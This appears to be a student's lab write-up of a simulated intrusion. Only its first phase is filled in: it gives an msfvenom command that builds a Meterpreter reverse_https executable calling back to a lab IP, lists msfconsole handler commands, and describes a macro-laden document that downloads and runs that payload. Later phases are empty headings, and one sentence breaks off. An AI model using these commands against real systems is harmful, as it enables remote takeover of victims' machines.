# Phase 0/1: Initial Access & Payload Deployment / RAT development
For this phase, I chose to use the Malicious Document Deployment. First I created a rat using the meterpreter reverse_https module, using port 25565 as it is a high port, and is used somewhat commonly (minecraft servers) using the following command `msfvenom -p windows/x86/meterpreter/reverse_https LHOST=10.0.17.29 LPORT=25565 -f exe > rat_25565.exe﻿﻿`. Following, I setup msfconsole with the following
```
msfconsole -q
use windows/x86/meterpreter/reverse_https
set LPORT 25565
set LHOST 10.0.17.29
execute -j
```
After which i setup the malicious payload, which in this case was the malicious document. For this document, I largely used the same format as the one studied in Initial Access and Execution, in which using the defined AutoRun macro I was able to fetch the executable from the c2 server and start the rat. In a real situation this could be a Below is proof of execution, with information about the session id.
<img width="1167" height="700" alt="image" src="https://github.com/user-attachments/assets/e61b6755-971e-47b8-8403-128c2e8663f3" />


# Phase 2: Host Enumeration & Data Staging 
# Phase 3: Non-Standard Data Exfil
# Phase 4: Local Privilege Escalation
# Phase 5: Log Analysis & Detection Evasion Review 
